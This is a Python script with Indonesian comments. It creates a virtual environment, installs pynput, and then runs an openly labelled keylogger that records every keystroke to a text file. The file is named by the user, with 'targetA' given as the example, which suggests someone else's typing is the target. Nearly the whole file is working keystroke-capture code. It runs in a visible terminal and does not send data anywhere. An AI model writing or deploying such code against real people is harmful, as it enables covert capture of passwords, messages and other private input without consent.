import os
import sys
import subprocess

def setup_and_run():
    venv_dir = "myenv"
    
    # 1. Cek apakah sudah di dalam venv
    if sys.prefix == sys.base_prefix:
        if not os.path.exists(venv_dir):
            print(f"[*] Membuat Virtual Environment ({venv_dir})...")
            subprocess.check_call([sys.executable, "-m", "venv", venv_dir])

        # Tentukan path python venv
        if os.name == "nt": # Windows
            python_executable = os.path.join(venv_dir, "Scripts", "python.exe")
        else: # Linux/Mac
            python_executable = os.path.join(venv_dir, "bin", "python")

        # 2. Instal pynput
        print("[*] Menginstal pynput...")
        subprocess.check_call([python_executable, "-m", "pip", "install", "pynput"], 
                              stdout=subprocess.DEVNULL, stderr=subprocess.STDOUT)

        # 3. Jalankan ulang skrip di dalam venv
        subprocess.run([python_executable, __file__])
        sys.exit()

# Jalankan setup
setup_and_run()

# --- KODE UTAMA (Berjalan setelah venv aktif) ---
from pynput import keyboard

def start_logging():
    print("\n" + "="*30)
    print("PROGRAM KeyLogger SUDAH AKTIF")
    print("="*30)

    # Input nama file
    file_name_input = input("File .txt nya mau dibuat nama apa? (contoh: targetA): ").strip()
    if not file_name_input.endswith(".txt"):
        full_filename = file_name_input + ".txt"
    else:
        full_filename = file_name_input

    print(f"\n[*] Logging dimulai ke file: {full_filename}")
    print("[*] Tekan ENTER untuk menghentikan program...")

    def keyPressed(key):
        with open(full_filename, 'a') as logKey:
            try:
                if hasattr(key, 'char') and key.char is not None:
                    logKey.write(key.char)
                elif key == keyboard.Key.space:
                    logKey.write(" ")
                elif key == keyboard.Key.enter:
                    logKey.write("\n")
                else:
                    logKey.write(f" [{str(key)}] ")
            except:
                pass

    # Jalankan listener di background
    listener = keyboard.Listener(on_press=keyPressed)
    listener.start()

    # Tunggu user tekan enter di terminal utama
    input() 
    
    listener.stop()
    print(f"\n[✓] File {full_filename} sudah dibuat.")
    
    # Bagian melihat isi file
    print("-" * 30)
    input(f"Tekan Enter untuk melihat isi file {full_filename}: ")
    
    print("\n--- ISI FILE ---")
    if os.path.exists(full_filename):
        with open(full_filename, 'r') as f:
            print(f.read())
    else:
        print("File tidak ditemukan.")
    print("--- SELESAI ---")

if __name__ == "__main__":
    try:
        start_logging()
    except KeyboardInterrupt:
        print("\nProgram dibatalkan.")
